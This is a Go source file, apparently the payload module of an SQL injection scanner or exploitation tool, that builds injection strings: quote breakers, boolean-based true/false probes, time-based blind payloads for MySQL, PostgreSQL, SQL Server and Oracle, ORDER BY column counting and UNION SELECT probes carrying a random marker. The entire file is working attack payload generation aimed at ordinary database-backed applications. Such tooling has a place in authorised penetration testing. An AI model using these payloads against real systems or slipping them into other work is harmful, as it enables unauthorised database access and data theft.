package payload

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"strconv"
	"strings"
)

func Marker() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "seq00000000"
	}
	return "seq" + hex.EncodeToString(buffer)
}

func number() int {
	buffer := make([]byte, 2)
	if _, err := rand.Read(buffer); err != nil {
		return 4919
	}
	value := int(buffer[0])<<8 | int(buffer[1])
	if value < 1000 {
		value += 1000
	}
	return value
}

func Prefixes() []string {
	return []string{"", "'", "\"", "')", "\")"}
}

func comments() []string {
	return []string{"-- -", "#"}
}

type Boolean struct {
	Prefix string
	True   string
	False  string
}

func Booleans(prefix string) []Boolean {
	value := number()
	left := strconv.Itoa(value)
	right := strconv.Itoa(value + 1)
	var out []Boolean
	for _, comment := range comments() {
		out = append(out, Boolean{
			Prefix: prefix,
			True:   prefix + " AND " + left + "=" + left + " " + comment,
			False:  prefix + " AND " + left + "=" + right + " " + comment,
		})
	}
	return out
}

func Breakers() []string {
	return []string{"'", "\"", "')", "' \"", "\\"}
}

func Times(prefix string, seconds int) []string {
	delay := strconv.Itoa(seconds)
	clock := "0:0:" + pad(seconds)
	bodies := []string{
		" AND SLEEP(" + delay + ")",
		" AND (SELECT " + strconv.Itoa(number()) + " FROM (SELECT SLEEP(" + delay + "))x)",
		" AND (SELECT PG_SLEEP(" + delay + "))",
		";SELECT PG_SLEEP(" + delay + ")",
		";WAITFOR DELAY '" + clock + "'",
		" WAITFOR DELAY '" + clock + "'",
		" AND (SELECT DBMS_PIPE.RECEIVE_MESSAGE('a'," + delay + ") FROM DUAL) IS NOT NULL",
	}
	var out []string
	for _, body := range bodies {
		for _, comment := range comments() {
			out = append(out, prefix+body+" "+comment)
		}
	}
	return out
}

func OrderBy(prefix string, column int) []string {
	var out []string
	for _, comment := range comments() {
		out = append(out, prefix+" ORDER BY "+strconv.Itoa(column)+" "+comment)
	}
	return out
}

func Union(prefix string, columns int, marker string) []string {
	position := make([]string, columns)
	for index := range position {
		position[index] = "NULL"
	}
	var out []string
	for slot := 0; slot < columns; slot++ {
		copied := make([]string, columns)
		copy(copied, position)
		copied[slot] = "'" + marker + "'"
		body := " UNION SELECT " + strings.Join(copied, ",")
		for _, comment := range comments() {
			out = append(out, prefix+body+" "+comment)
		}
	}
	return out
}

func pad(seconds int) string {
	return fmt.Sprintf("%02d", seconds)
}
